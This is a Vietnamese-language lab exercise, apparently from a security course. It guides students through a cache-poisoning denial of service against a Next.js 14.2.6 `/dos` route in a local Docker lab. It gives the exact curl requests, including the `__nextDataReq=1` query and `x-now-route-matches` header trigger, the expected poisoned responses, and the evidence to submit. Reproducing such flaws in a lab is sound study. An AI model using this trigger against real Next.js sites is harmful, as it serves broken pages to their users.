# CP1 — Câu 1: Denial of Service qua Cache Poisoning

## Mục tiêu

Chứng minh route SSR `/dos` có thể bị đầu độc bằng JSON `pageProps`, khiến một
request sạch sau đó nhận representation không còn phù hợp với trang HTML.

CP1 chỉ làm việc với `/dos` và header `x-lab-marker`. Không dùng `/xss` hoặc
`User-Agent` làm payload trong câu này.

## Chuẩn bị

Khởi động bản dễ tổn thương, rồi tạo trạng thái cache mới cho **riêng câu 1**:

```bash
cd lab/lab07-nextjs-cache-chain
./script.sh up 14.2.6
./script.sh reset
```

Chờ `docker compose ps` hiển thị `victim` là `healthy`.

## Bước 1 — Chứng minh baseline HTML

Gửi hai request bình thường với marker khác nhau:

```bash
curl -i --fail \
  -H 'x-lab-marker: CP1-BASELINE-A' \
  http://127.0.0.1:3007/dos
```

```bash
curl -i --fail \
  -H 'x-lab-marker: CP1-BASELINE-B' \
  http://127.0.0.1:3007/dos
```

Ghi lại các giá trị sau từ cả hai response:

| Trường | Kỳ vọng |
| --- | --- |
| Status | `200` |
| `Content-Type` | `text/html; charset=utf-8` |
| `Cache-Control` | `private, no-cache, no-store, max-age=0, must-revalidate` |
| `id="representation"` | `HTML_PAGE` |
| `id="marker"` | đúng marker vừa gửi |
| `id="render-id"` | hai UUID khác nhau |

Hai `render-id` khác nhau là bằng chứng baseline được render mới; đây chưa phải
lỗ hổng.

## Bước 2 — Tạo poison response

Gửi crafted request sau. Đây là request duy nhất của CP1 có trigger
`__nextDataReq=1` và `x-now-route-matches`:

```bash
curl -i --fail \
  -H 'x-lab-marker: CP1-POISON-001' \
  -H 'x-now-route-matches: 1' \
  'http://127.0.0.1:3007/dos?__nextDataReq=1'
```

Ghi lại toàn bộ header và body. Kết quả mong đợi:

```text
Content-Type: application/json
Cache-Control: s-maxage=1, stale-while-revalidate
```

Trong JSON phải có dạng tương tự:

```json
{
  "pageProps": {
    "renderId": "...",
    "requestMarker": "CP1-POISON-001"
  },
  "__N_SSP": true
}
```

Lưu `renderId` của response này; gọi là `POISON_RENDER_ID`.

## Bước 3 — Chứng minh request sạch bị replay

Ngay sau bước 2, gửi request **không có** query `__nextDataReq`, không có
`x-now-route-matches` và không có `x-lab-marker`:

```bash
curl -i --fail \
  -H 'User-Agent: CP1-CLEAN-VICTIM' \
  http://127.0.0.1:3007/dos
```

Đây là request quyết định verdict. So sánh với poison response:

| Kiểm tra | PASS cần thấy |
| --- | --- |
| Request sạch | không chứa trigger hay marker poison |
| Body | JSON `pageProps` thay vì trang `/dos` HTML bình thường |
| Marker | `CP1-POISON-001` |
| Render ID | đúng `POISON_RENDER_ID` |
| Digest body | có thể dùng để đối chiếu, phải trùng poison response |

Nếu clean response là HTML mới, marker `clean` và `renderId` mới thì ghi kết
quả âm: chưa quan sát native replay trong lần chạy đó. Không thêm proxy cache
hoặc cache tự viết để biến kết quả âm thành PASS.

## Kiểm tra tự động (tuỳ chọn)

Sau một lần reset riêng, runner thực hiện chuỗi `baseline → poison → clean`:

```bash
./script.sh reset
./script.sh run
```

Runner ghi raw response và summary tại `evidence/dos-14.2.6/`. Exit `0` chỉ có
nghĩa là marker và `renderId` poison được phát lại; vẫn nộp evidence HTTP của
phép đo của bạn.

## Bài nộp và kết luận

Nộp hai baseline response, poison response và clean response. Bảng so sánh
phải có `Content-Type`, `Cache-Control`, marker, render ID và digest/body
evidence. Kết luận rõ rằng đây là DoS ở mức route: người dùng sạch nhận JSON
thay vì HTML, không phải toàn bộ server ngừng hoạt động.
